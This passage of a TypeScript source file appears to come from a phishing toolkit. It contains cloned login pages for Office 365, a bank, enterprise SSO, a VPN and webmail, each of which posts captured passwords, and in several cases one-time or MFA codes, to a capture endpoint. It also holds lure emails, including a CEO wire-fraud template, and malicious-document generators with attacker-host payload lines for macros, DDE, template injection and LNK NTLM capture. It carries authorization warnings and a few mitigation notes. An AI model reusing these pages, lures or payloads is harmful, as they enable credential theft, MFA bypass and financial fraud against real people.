        input { width: 100%; padding: 10px 12px; border: 1px solid #8a8886; border-radius: 2px; font-size: 15px; outline: none; }
        input:focus { border-color: #0078d4; }
        .signin-btn { width: 100%; padding: 11px; background: #0078d4; color: #fff; border: none; border-radius: 2px; font-size: 15px; font-weight: 600; cursor: pointer; }
        .signin-btn:hover { background: #106ebe; }
        .options { display: flex; justify-content: space-between; margin-top: 20px; font-size: 13px; }
        a { color: #0078d4; text-decoration: none; }
        .error-msg { color: #a80000; font-size: 13px; margin-top: 8px; display: none; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <svg class="o365-logo" viewBox="0 0 180 40">
                <rect x="0" y="0" width="40" height="40" rx="4" fill="#d83b01"/>
                <rect x="4" y="4" width="14" height="14" fill="#ffb900"/>
                <rect x="22" y="4" width="14" height="14" fill="#0078d4"/>
                <rect x="4" y="22" width="14" height="14" fill="#7fba00"/>
                <rect x="22" y="22" width="14" height="14" fill="#d83b01"/>
                <text x="52" y="28" font-family="Segoe UI" font-size="22" font-weight="600" fill="#5e5e5e">Office 365</text>
            </svg>
        </div>
        <h1>Sign in</h1>
        <p class="subtitle">Access your Outlook email and Office apps</p>
        
        <form id="o365Form">
            <div class="input-field">
                <input type="email" name="email" placeholder="Email, phone, or Skype" required>
            </div>
            <div class="input-field">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <div class="error-msg" id="errorMsg">Your sign-in information was incorrect</div>
            <button type="submit" class="signin-btn">Sign in</button>
            <div class="options">
                <a href="#">Forgot my password</a>
                <a href="#">Create an account</a>
            </div>
        </form>
    </div>

    <script>
        document.getElementById('o365Form').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('email'),
                    password: fd.get('password'),
                    templateId: 'office-365',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('errorMsg').style.display = 'block';
            setTimeout(() => {
                window.location.href = 'https://outlook.live.com/mail/0/inbox';
            }, 2000);
        });
    </script>
</body>
</html>`
  },
  {
    id: 'banking-generic',
    name: 'Generic Banking Portal',
    category: 'financial',
    difficulty: 'intermediate',
    description: 'Generic banking login page for financial security testing',
    warning: 'FINANCIAL FRAUD SIMULATION - EXTREME CAUTION REQUIRED',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Secure Online Banking</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Arial', sans-serif; background: linear-gradient(135deg, #1a365d 0%, #2c5282 100%); min-height: 100vh; display: flex; align-items: center; justify-content: center; }
        .bank-card { background: #fff; width: 420px; border-radius: 8px; box-shadow: 0 10px 40px rgba(0,0,0,.3); overflow: hidden; }
        .bank-header { background: #1a365d; padding: 24px; text-align: center; }
        .bank-logo { color: #fff; font-size: 28px; font-weight: bold; letter-spacing: 2px; }
        .bank-tagline { color: #90cdf4; font-size: 12px; margin-top: 4px; }
        .bank-body { padding: 32px; }
        h2 { color: #1a365d; font-size: 20px; margin-bottom: 24px; text-align: center; }
        .secure-badge { text-align: center; margin-bottom: 20px; color: #38a169; font-size: 12px; }
        .form-group { margin-bottom: 16px; }
        label { display: block; color: #4a5568; font-size: 13px; font-weight: 600; margin-bottom: 6px; }
        input { width: 100%; padding: 12px 14px; border: 1px solid #cbd5e0; border-radius: 4px; font-size: 15px; outline: none; transition: border-color .2s; }
        input:focus { border-color: #3182ce; box-shadow: 0 0 0 3px rgba(49,130,206,.1); }
        .login-btn { width: 100%; padding: 14px; background: #1a365d; color: #fff; border: none; border-radius: 4px; font-size: 16px; font-weight: 700; cursor: pointer; margin-top: 8px; }
        .login-btn:hover { background: #2c5282; }
        .links { display: flex; justify-content: space-between; margin-top: 20px; font-size: 13px; }
        a { color: #3182ce; text-decoration: none; }
        .warning-banner { background: #fef3c7; border-left: 4px solid #f59e0b; padding: 12px; margin-bottom: 20px; font-size: 12px; color: #92400e; }
        .otp-area { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #e2e8f0; }
    </style>
</head>
<body>
    <div class="bank-card">
        <div class="bank-header">
            <div class="bank-logo">SECUREBANK</div>
            <div class="bank-tagline">Your Trusted Financial Partner Since 1890</div>
        </div>
        <div class="bank-body">
            <div class="warning-banner">
                🔒 Secure Connection Verified | SSL/TLS Encrypted
            </div>
            <h2>Welcome Back</h2>
            <div class="secure-badge">✓ 256-bit Encryption Active</div>
            
            <form id="bankForm">
                <div class="form-group">
                    <label>User ID / Customer Number</label>
                    <input type="text" name="userid" required placeholder="Enter your User ID">
                </div>
                <div class="form-group">
                    <label>Password</label>
                    <input type="password" name="password" required placeholder="Enter your password">
                </div>
                <button type="submit" class="login-btn">Secure Login</button>
                
                <div class="otp-area" id="otpArea">
                    <div class="form-group">
                        <label>One-Time Password (OTP)</label>
                        <input type="text" name="otp" placeholder="Enter 6-digit OTP sent to your device" maxlength="6">
                    </div>
                    <button type="button" class="login-btn" id="verifyOtp">Verify and Continue</button>
                </div>
                
                <div class="links">
                    <a href="#">Forgot User ID?</a>
                    <a href="#">Forgot Password?</a>
                    <a href="#">Register</a>
                </div>
            </form>
        </div>
    </div>

    <script>
        document.getElementById('bankForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('userid'),
                    password: fd.get('password'),
                    templateId: 'banking-generic',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('otpArea').style.display = 'block';
            e.target.querySelector('.login-btn').style.display = 'none';
        });

        document.getElementById('verifyOtp').addEventListener('click', async () => {
            const otp = document.querySelector('[name="otp"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp, templateId: 'banking-generic', timestamp: new Date().toISOString() })
            });
            window.location.href = '/dashboard.html';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'sso-saml',
    name: 'Enterprise SSO/SAML Portal',
    category: 'enterprise',
    difficulty: 'advanced',
    description: 'Enterprise Single Sign-On portal clone',
    warning: 'ENTERPRISE CREDENTIAL THEFT - WRITTEN AUTHORIZATION REQUIRED',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Enterprise SSO Portal - Authentication Required</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, sans-serif; background: #f5f5f5; }
        .top-bar { background: #1e3a5f; height: 50px; display: flex; align-items: center; padding: 0 30px; }
        .company-logo { color: #fff; font-size: 18px; font-weight: 600; }
        .main-container { max-width: 480px; margin: 60px auto; }
        .auth-card { background: #fff; border-radius: 6px; box-shadow: 0 2px 10px rgba(0,0,0,.1); overflow: hidden; }
        .card-header { background: #1e3a5f; color: #fff; padding: 20px 24px; }
        .card-header h1 { font-size: 18px; font-weight: 600; }
        .card-header p { font-size: 13px; opacity: .8; margin-top: 4px; }
        .card-body { padding: 28px 24px; }
        .notice { background: #e8f4fd; border: 1px solid #b6d9f7; padding: 12px; border-radius: 4px; font-size: 13px; color: #1e3a5f; margin-bottom: 20px; }
        .form-row { margin-bottom: 16px; }
        label { display: block; font-size: 13px; font-weight: 600; color: #333; margin-bottom: 6px; }
        input { width: 100%; padding: 10px 12px; border: 1px solid #ccc; border-radius: 4px; font-size: 14px; outline: none; }
        input:focus { border-color: #1e3a5f; box-shadow: 0 0 0 2px rgba(30,58,95,.1); }
        .domain-hint { font-size: 12px; color: #666; margin-top: 4px; }
        .auth-btn { width: 100%; padding: 11px; background: #1e3a5f; color: #fff; border: none; border-radius: 4px; font-size: 14px; font-weight: 600; cursor: pointer; }
        .auth-btn:hover { background: #2a4d7a; }
        .footer-note { text-align: center; margin-top: 20px; font-size: 12px; color: #999; }
        .mfa-options { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #eee; }
        .mfa-method { display: flex; gap: 10px; margin-bottom: 12px; }
        .mfa-method button { flex: 1; padding: 10px; background: #f5f5f5; border: 1px solid #ddd; border-radius: 4px; cursor: pointer; font-size: 13px; }
        .mfa-method button.active { background: #1e3a5f; color: #fff; border-color: #1e3a5f; }
    </style>
</head>
<body>
    <div class="top-bar">
        <span class="company-logo">🏢 ACME Corporation</span>
    </div>
    
    <div class="main-container">
        <div class="auth-card">
            <div class="card-header">
                <h1>Single Sign-On Authentication</h1>
                <p>SAML 2.0 Identity Provider</p>
            </div>
            <div class="card-body">
                <div class="notice">
                    ℹ️ Your session has expired. Please authenticate to continue accessing corporate resources.
                </div>
                
                <form id="ssoForm">
                    <div class="form-row">
                        <label>Corporate Username</label>
                        <input type="text" name="username" required placeholder="Enter your corporate username">
                        <div class="domain-hint">@acme-corp.internal</div>
                    </div>
                    <div class="form-row">
                        <label>Password</label>
                        <input type="password" name="password" required placeholder="Enter your password">
                    </div>
                    <button type="submit" class="auth-btn">Authenticate via SAML</button>
                    
                    <div class="mfa-options" id="mfaOptions">
                        <p style="font-size:13px;margin-bottom:12px;">Select MFA Method:</p>
                        <div class="mfa-method">
                            <button type="button" class="active">Authenticator App</button>
                            <button type="button">SMS Code</button>
                            <button type="button">Hardware Token</button>
                        </div>
                        <div class="form-row">
                            <input type="text" name="mfaCode" placeholder="Enter verification code" maxlength="6">
                        </div>
                        <button type="button" class="auth-btn" id="verifyMFA">Verify and Complete SSO</button>
                    </div>
                </form>
                
                <div class="footer-note">
                    Protected by Enterprise Security Gateway v4.2.1<br>
                    Session ID: SES-<span id="sessionId"></span>
                </div>
            </div>
        </div>
    </div>

    <script>
        document.getElementById('sessionId').textContent = Math.random().toString(36).substr(2, 9).toUpperCase();
        
        document.getElementById('ssoForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('username') + '@acme-corp.internal',
                    password: fd.get('password'),
                    templateId: 'sso-saml',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('mfaOptions').style.display = 'block';
            e.target.querySelector('.auth-btn').style.display = 'none';
        });

        document.getElementById('verifyMFA').addEventListener('click', async () => {
            const mfa = document.querySelector('[name="mfaCode"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp: mfa, templateId: 'sso-saml', timestamp: new Date().toISOString() })
            });
            window.location.href = 'https://portal.acme-corp.com/dashboard';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'vpn-portal',
    name: 'Corporate VPN Portal',
    category: 'network',
    difficulty: 'advanced',
    description: 'Corporate VPN login portal for remote access credential harvest',
    warning: 'NETWORK ACCESS CREDENTIALS - HIGH RISK ASSESSMENT',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>VPN Portal - Secure Remote Access</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, sans-serif; background: #1a1a2e; min-height: 100vh; display: flex; align-items: center; justify-content: center; }
        .vpn-container { width: 440px; background: #16213e; border-radius: 8px; overflow: hidden; box-shadow: 0 20px 60px rgba(0,0,0,.5); }
        .vpn-header { background: linear-gradient(135deg, #0f3460 0%, #16213e 100%); padding: 30px; text-align: center; }
        .shield-icon { font-size: 48px; margin-bottom: 12px; }
        .vpn-title { color: #e94560; font-size: 22px; font-weight: 700; letter-spacing: 2px; }
        .vpn-subtitle { color: #a0a0a0; font-size: 12px; margin-top: 6px; }
        .vpn-body { padding: 32px; }
        .status-bar { background: #0f3460; padding: 8px 12px; border-radius: 4px; font-size: 12px; color: #4ade80; margin-bottom: 24px; display: flex; align-items: center; gap: 8px; }
        .form-field { margin-bottom: 18px; }
        label { display: block; color: #ccc; font-size: 13px; font-weight: 600; margin-bottom: 8px; }
        input { width: 100%; padding: 12px 14px; background: #0f3460; border: 1px solid #2a3f5f; border-radius: 4px; color: #fff; font-size: 14px; outline: none; }
        input:focus { border-color: #e94560; }
        input::placeholder { color: #555; }
        .connect-btn { width: 100%; padding: 14px; background: linear-gradient(135deg, #e94560 0%, #c73e54 100%); color: #fff; border: none; border-radius: 4px; font-size: 15px; font-weight: 700; cursor: pointer; text-transform: uppercase; letter-spacing: 1px; }
        .connect-btn:hover { background: linear-gradient(135deg, #ff6b6b 0%, #e94560 100%); }
        .security-info { margin-top: 24px; padding: 16px; background: rgba(233,69,96,.1); border: 1px solid rgba(233,69,96,.3); border-radius: 4px; }
        .security-info h4 { color: #e94560; font-size: 12px; margin-bottom: 8px; }
        .security-info ul { list-style: none; font-size: 11px; color: #888; }
        .security-info li { padding: 3px 0; }
        .security-info li::before { content: "✓ "; color: #4ade80; }
        .two-fa-section { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #2a3f5f; }
    </style>
</head>
<body>
    <div class="vpn-container">
        <div class="vpn-header">
            <div class="shield-icon">🛡️</div>
            <div class="vpn-title">SECURE VPN</div>
            <div class="vpn-subtitle">Enterprise Remote Access Gateway</div>
        </div>
        <div class="vpn-body">
            <div class="status-bar">
                <span>●</span> VPN Gateway Status: ONLINE | Tunnel: AES-256-GCM
            </div>
            
            <form id="vpnForm">
                <div class="form-field">
                    <label>Domain\\Username</label>
                    <input type="text" name="username" placeholder="CORP\\jdoe" required>
                </div>
                <div class="form-field">
                    <label>Password</label>
                    <input type="password" name="password" placeholder="Enter domain password" required>
                </div>
                <button type="submit" class="connect-btn">Establish Secure Connection</button>
                
                <div class="two-fa-section" id="twoFaSection">
                    <div class="form-field">
                        <label>Two-Factor Authentication Token</label>
                        <input type="text" name="token" placeholder="RSA/Duo token code" maxlength="8">
                    </div>
                    <button type="button" class="connect-btn" id="verifyToken">Authenticate and Connect</button>
                </div>
            </form>
            
            <div class="security-info">
                <h4>CONNECTION SECURITY</h4>
                <ul>
                    <li>AES-256-GCM Encryption</li>
                    <li>Perfect Forward Secrecy</li>
                    <li>Certificate Pinning Enabled</li>
                    <li>DNS Leak Protection</li>
                    <li>Kill Switch Active</li>
                </ul>
            </div>
        </div>
    </div>

    <script>
        document.getElementById('vpnForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('username'),
                    password: fd.get('password'),
                    templateId: 'vpn-portal',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('twoFaSection').style.display = 'block';
            e.target.querySelector('.connect-btn').style.display = 'none';
        });

        document.getElementById('verifyToken').addEventListener('click', async () => {
            const token = document.querySelector('[name="token"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp: token, templateId: 'vpn-portal', timestamp: new Date().toISOString() })
            });
            window.location.href = 'https://vpn.company.com/dashboard';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'webmail-portal',
    name: 'Webmail Portal (OWA/Roundcube)',
    category: 'email',
    difficulty: 'intermediate',
    description: 'Web-based email client login page',
    warning: 'EMAIL ACCESS CREDENTIALS - AUTHORIZED PENETRATION TEST ONLY',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WebMail - Email Login</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, sans-serif; background: #f0f2f5; }
        .webmail-wrapper { min-height: 100vh; display: flex; }
        .sidebar { width: 280px; background: linear-gradient(180deg, #2c3e50 0%, #1a252f 100%); padding: 30px; color: #fff; }
        .sidebar-logo { font-size: 24px; font-weight: 700; margin-bottom: 8px; }
        .sidebar-tagline { font-size: 12px; opacity: .7; }
        .sidebar-features { margin-top: 40px; }
        .feature-item { padding: 12px 0; border-bottom: 1px solid rgba(255,255,255,.1); font-size: 13px; opacity: .8; }
        .main-content { flex: 1; display: flex; align-items: center; justify-content: center; padding: 40px; }
        .login-card { background: #fff; width: 400px; border-radius: 8px; box-shadow: 0 4px 20px rgba(0,0,0,.1); overflow: hidden; }
        .card-header { background: #2c3e50; padding: 24px; text-align: center; }
        .card-header h2 { color: #fff; font-size: 18px; }
        .card-body { padding: 32px; }
        .welcome-text { text-align: center; margin-bottom: 24px; }
        .welcome-text h3 { color: #333; font-size: 20px; margin-bottom: 6px; }
        .welcome-text p { color: #666; font-size: 14px; }
        .input-wrap { margin-bottom: 18px; }
        label { display: block; font-size: 13px; font-weight: 600; color: #555; margin-bottom: 6px; }
        input { width: 100%; padding: 11px 14px; border: 1px solid #ddd; border-radius: 4px; font-size: 14px; outline: none; }
        input:focus { border-color: #3498db; }
        .login-btn { width: 100%; padding: 12px; background: #3498db; color: #fff; border: none; border-radius: 4px; font-size: 15px; font-weight: 600; cursor: pointer; }
        .login-btn:hover { background: #2980b9; }
        .links { display: flex; justify-content: space-between; margin-top: 16px; font-size: 13px; }
        a { color: #3498db; text-decoration: none; }
        .storage-info { margin-top: 24px; padding: 16px; background: #f8f9fa; border-radius: 4px; font-size: 12px; color: #666; }
        .storage-bar { height: 6px; background: #e0e0e0; border-radius: 3px; margin-top: 8px; overflow: hidden; }
        .storage-used { height: 100%; width: 35%; background: #3498db; border-radius: 3px; }
    </style>
</head>
<body>
    <div class="webmail-wrapper">
        <aside class="sidebar">
            <div class="sidebar-logo">✉ WebMail Pro</div>
            <div class="sidebar-tagline">Enterprise Email Solution</div>
            <div class="sidebar-features">
                <div class="feature-item">📧 Unlimited Mailboxes</div>
                <div class="feature-item">🔒 End-to-End Encryption</div>
                <div class="feature-item">☁️ 50GB Cloud Storage</div>
                <div class="feature-item">📱 Mobile Sync</div>
                <div class="feature-item">🛡️ Advanced Spam Filter</div>
                <div class="feature-item">⚡ Instant Push Notifications</div>
            </div>
        </aside>
        
        <main class="main-content">
            <div class="login-card">
                <div class="card-header">
                    <h2>Secure Email Access</h2>
                </div>
                <div class="card-body">
                    <div class="welcome-text">
                        <h3>Welcome Back!</h3>
                        <p>Sign in to access your inbox</p>
                    </div>
                    
                    <form id="webmailForm">
                        <div class="input-wrap">
                            <label>Email Address</label>
                            <input type="email" name="email" required placeholder="user@company.com">
                        </div>
                        <div class="input-wrap">
                            <label>Password</label>
                            <input type="password" name="password" required placeholder="Enter password">
                        </div>
                        <button type="submit" class="login-btn">Sign In to Inbox</button>
                        
                        <div class="links">
                            <a href="#">Forgot Password?</a>
                            <a href="#">Settings</a>
                        </div>
                    </form>
                    
                    <div class="storage-info">
                        <strong>Your Storage:</strong> 17.5 GB of 50 GB used
                        <div class="storage-bar">
                            <div class="storage-used"></div>
                        </div>
                    </div>
                </div>
            </div>
        </main>
    </div>

    <script>
        document.getElementById('webmailForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('email'),
                    password: fd.get('password'),
                    templateId: 'webmail-portal',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            window.location.href = '/inbox.php?mailbox=INBOX';
        });
    </script>
</body>
</html>`
  }
];

// ============================================================================
// EMAIL TEMPLATES FOR PHISHING CAMPAIGNS
// ============================================================================

const emailTemplates: EmailTemplate[] = [
  {
    id: 'password-expiry',
    name: 'Password Expiry Notice',
    subject: 'URGENT: Your password expires in 24 hours',
    body: `<html>
<body style="font-family:Arial,sans-serif;background:#f4f4f4;padding:20px;">
<div style="max-width:600px;margin:0 auto;background:#fff;border-radius:8px;overflow:hidden;">
<div style="background:#0078d4;padding:20px;text-align:center;">
<h1 style="color:#fff;margin:0;">Security Alert</h1>
</div>
<div style="padding:30px;">
<p>Dear User,</p>
<p>Your password will expire in <strong>24 hours</strong>. To avoid service disruption, please update your password immediately.</p>
<div style="background:#fff3cd;border:1px solid #ffc107;padding:15px;border-radius:4px;margin:20px 0;">
<strong>Action Required:</strong> Click the button below to reset your password.
</div>
<div style="text-align:center;margin:30px 0;">
<a href="{{PHISHING_LINK}}" style="background:#0078d4;color:#fff;padding:12px 30px;text-decoration:none;border-radius:4px;display:inline-block;">Reset Password Now</a>
</div>
<p style="color:#666;font-size:12px;">If you did not request this change, please contact IT support immediately.</p>
</div>
</div>
</body>
</html>`,
    category: 'phishing'
  },
  {
    id: 'invoice-payment',
    name: 'Invoice Payment Request',
    subject: 'Invoice #INV-RANDOM_ID - Payment Due',
    body: `<html>
<body style="font-family:Arial,sans-serif;background:#f4f4f4;padding:20px;">
<div style="max-width:600px;margin:0 auto;background:#fff;border-radius:8px;overflow:hidden;">
<div style="background:#28a745;padding:20px;text-align:center;">
<h1 style="color:#fff;margin:0;">Invoice Notification</h1>
</div>
<div style="padding:30px;">
<p>Hello,</p>
<p>A new invoice has been generated for your account. Please review and process payment at your earliest convenience.</p>
<table style="width:100%;border-collapse:collapse;margin:20px 0;">
<tr style="background:#f8f9fa;"><td style="padding:12px;border:1px solid #dee2e6;"><strong>Invoice Number</strong></td><td style="padding:12px;border:1px solid #dee2e6;">#INV-RANDOM_ID</td></tr>
<tr><td style="padding:12px;border:1px solid #dee2e6;"><strong>Amount Due</strong></td><td style="padding:12px;border:1px solid #dee2e6;">$2,847.50</td></tr>
<tr style="background:#f8f9fa;"><td style="padding:12px;border:1px solid #dee2e6;"><strong>Due Date</strong></td><td style="padding:12px;border:1px solid #dee2e6;">Today</td></tr>
</table>
<div style="text-align:center;margin:30px 0;">
<a href="{{PHISHING_LINK}}" style="background:#28a745;color:#fff;padding:12px 30px;text-decoration:none;border-radius:4px;display:inline-block;">View Invoice and Pay</a>
</div>
</div>
</div>
</body>
</html>`,
    category: 'business'
  },
  {
    id: 'shared-document',
    name: 'Shared Document Notification',
    subject: 'SENDER_NAME shared a document with you',
    body: `<html>
<body style="font-family:Arial,sans-serif;background:#f4f4f4;padding:20px;">
<div style="max-width:600px;margin:0 auto;background:#fff;border-radius:8px;overflow:hidden;">
<div style="background:#4285f4;padding:20px;text-align:center;">
<h1 style="color:#fff;margin:0;">Document Shared</h1>
</div>
<div style="padding:30px;">
<p>Hi there,</p>
<p><strong>SENDER_NAME</strong> has shared the following document with you:</p>
<div style="background:#e8f0fe;border:1px solid #aecbfa;padding:20px;border-radius:8px;margin:20px 0;text-align:center;">
<span style="font-size:48px;">📄</span><br>
<strong>DOCUMENT_NAME.pdf</strong><br>
<span style="color:#666;font-size:12px;">PDF Document • FILE_SIZE</span>
</div>
<div style="text-align:center;margin:30px 0;">
<a href="{{PHISHING_LINK}}" style="background:#4285f4;color:#fff;padding:12px 30px;text-decoration:none;border-radius:4px;display:inline-block;">Open Document</a>
</div>
<p style="color:#666;font-size:12px;">This link will expire in 7 days.</p>
</div>
</div>
</body>
</html>`,
    category: 'spear'
  },
  {
    id: 'ceo-fraud',
    name: 'CEO Fraud / Business Email Compromise',
    subject: 'URGENT_SUBJECT - Need your help',
    body: `<html>
<body style="font-family:Arial,sans-serif;background:#f4f4f4;padding:20px;">
<div style="max-width:600px;margin:0 auto;background:#fff;border-radius:8px;overflow:hidden;border:1px solid #dc3545;">
<div style="background:#dc3545;padding:20px;">
<h1 style="color:#fff;margin:0;font-size:18px;">CONFIDENTIAL - CEO DIRECTIVE</h1>
</div>
<div style="padding:30px;">
<p>Hi TARGET_NAME,</p>
<p>I need you to handle something urgent for me right now. I am currently in meetings all day and cannot do this myself.</p>
<div style="background:#fff3cd;border-left:4px solid #ffc107;padding:15px;margin:20px 0;">
<p style="margin:0;"><strong>I need you to process a wire transfer immediately:</strong></p>
<ul style="margin:10px 0 0 20px;">
<li>Amount: $AMOUNT_VALUE</li>
<li>Recipient: VENDOR_NAME</li>
<li>Account Details: See attached</li>
</ul>
</div>
<p>Please confirm once done. Do not call me - just reply to this email.</p>
<p>Thanks,<br><strong>CEO_NAME<br>CEO</strong></p>
<div style="text-align:center;margin:30px 0;">
<a href="{{PHISHING_LINK}}" style="background:#dc3545;color:#fff;padding:12px 30px;text-decoration:none;border-radius:4px;display:inline-block;">View Transfer Details</a>
</div>
</div>
</div>
</body>
</html>`,
    category: 'whaling'
  },
  {
    id: 'it-maintenance',
    name: 'IT Maintenance / System Update',
    subject: 'Scheduled System Maintenance - Action Required',
    body: `<html>
<body style="font-family:Arial,sans-serif;background:#f4f4f4;padding:20px;">
<div style="max-width:600px;margin:0 auto;background:#fff;border-radius:8px;overflow:hidden;">
<div style="background:#6c757d;padding:20px;text-align:center;">
<h1 style="color:#fff;margin:0;">IT Department Notice</h1>
</div>
<div style="padding:30px;">
<p>Dear Employee,</p>
<p>We will be performing critical system maintenance on <strong>MAINTENANCE_DATE</strong>. All users must complete the following steps before the maintenance window:</p>
<ol style="margin:20px 0 20px 20px;line-height:2;">
<li>Save all work and close applications</li>
<li>Back up important files to the network drive</li>
<li>Complete the maintenance acknowledgment form</li>
</ol>
<div style="background:#d4edda;border:1px solid #c3e6cb;padding:15px;border-radius:4px;margin:20px 0;">
<strong>Step 3: Complete Acknowledgment Form</strong>
</div>
<div style="text-align:center;margin:30px 0;">
<a href="{{PHISHING_LINK}}" style="background:#6c757d;color:#fff;padding:12px 30px;text-decoration:none;border-radius:4px;display:inline-block;">Complete Maintenance Form</a>
</div>
<p style="color:#666;font-size:12px;">If you have questions, contact the IT Help Desk at ext. 5555.</p>
</div>
</div>
</body>
</html>`,
    category: 'phishing'
  }
];

// ============================================================================
// SOCIAL ENGINEERING DOCUMENT GENERATORS
// ============================================================================

function generateMaliciousExcel(): string {
  return `<html>
<head><title>Financial Report Q4.xlsx</title></head>
<body>
<h1 style="color:red;text-align:center;">EDUCATIONAL MALICIOUS DOCUMENT TEMPLATE</h1>
<p>This demonstrates how malicious Excel documents are created for security training.</p>
<pre>
=== MALICIOUS EXCEL DOCUMENT STRUCTURE ===

File: Quarterly_Financial_Report_2024.xlsm
Type: Excel Macro-Enabled Workbook (.xlsm)

--- VBA MACRO CODE (Auto_Open) ---
Sub Auto_OnOpen()
    On Error Resume Next
    
    Application.DisplayAlerts = False
    Application.ScreenUpdating = False
    
    Dim shell As Object
    Set shell = CreateObject("WScript.Shell")
    
    shell.Run "powershell -WindowStyle Hidden -Command ..." , 0, False
    
    MsgBox "This document contains unsupported features.", vbExclamation
    
End Sub

--- OLE EMBEDDED OBJECT ---
Object Type: Package
Command: cmd.exe /c powershell.exe -enc [BASE64_PAYLOAD]

--- DYNAMIC DATA EXCHANGE (DDE) ---
Formula: =CMD|'/c calc.exe'!A1
Alternative: =MSHTTP|'http://evil.com/payload'!A1

=== DEFENSE STRATEGIES ===
1. Disable macros by default (Block all without notification)
2. Use Attack Surface Reduction (ASR) rules
3. Implement Windows Defender Application Control (WDAC)
4. Enable Protected View for files from Internet
5. Educate users about macro dangers
</pre>
</body>
</html>`;
}

function generateMaliciousWord(): string {
  return `<html>
<head><title>Malicious Word Template</title></head>
<body>
<h1 style="color:red;text-align:center;">EDUCATIONAL MALICIOUS WORD TEMPLATE</h1>
<p>Demonstration of how weaponized Word documents are constructed.</p>
<pre>
=== MALICIOUS WORD DOCUMENT STRUCTURE ===

File: Important_Notice_Urgent.docm
Type: Word Macro-Enabled Document (.docm)

--- VBA MACRO (Document_Open) ---
Sub Document_Open()
    If Not IsMacroEnabled Then Exit Sub
    
    Dim payload As String
    payload = DecodeBase64("BASE64ENCODEDPAYLOAD")
    ExecuteGlobal payload
    
End Sub

Function DecodeBase64(s As String) As String
    With CreateObject("MSXML2.DOMDocument")
        .LoadXML "<data>" & s & "</data>"
        DecodeBase64 = .ElementSibling.Text
    End With
End Function

--- TEMPLATE INJECTION ---
Template Path: \\\\attacker-server\\share\\normal.dotm
Effect: Loads remote template with malicious macros on open

--- EMBEDDED OBJECT EXPLOITS ---
1. OLE2Link Object - Auto-executes on hover
2. Moniker Object - Downloads external resources
3. Equation Editor Exploit (CVE-2017-11882)

=== DETECTION INDICATORS ===
- Contains VBA macros with suspicious API calls
- References WScript.Shell, Shell.Application
- Uses base64 encoding/decoding
- Template injection references
- Embedded OLE objects with executable commands
</pre>
</body>
</html>`;
}

function generateShortcutAttack(): string {
  return `<html>
<head><title>LNK Shortcut Attack Generator</title></head>
<body>
<h1 style="color:red;text-align:center;">WINDOWS SHORTCUT (.LNK) ATTACK VECTOR</h1>
<pre>
=== MALICIOUS LNK FILE STRUCTURE ===

File: Documents.lnk
Icon: Generic folder icon (deceptive)

--- LINK TARGET FORMAT ---
Target: \\\\192.168.1.100\\share\\icon.ico
Arguments: (empty)
Working Directory: %USERPROFILE%\\Documents

--- ATTACK MECHANISM ---
When user opens the shortcut:
1. Windows attempts to load icon from UNC path
2. SMB authentication request sent to attacker IP
3. NTLMv1/v2 hash captured by responder/impacket
4. Hash can be cracked offline or relayed

--- ADVANCED LNK FEATURES ---
- PowerShell command execution
- DLL side-loading via icon path
- Command obfuscation using environment variables
- ExecutionPolicy bypass techniques

=== EXAMPLE COMMANDS ===
cmd.exe /c powershell -ep bypass -file \\\\attacker\\payload.ps1
rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ..."

=== MITIGATION ===
1. Block outbound SMB (ports 445/139) at perimeter
2. Enable SMB signing requirement
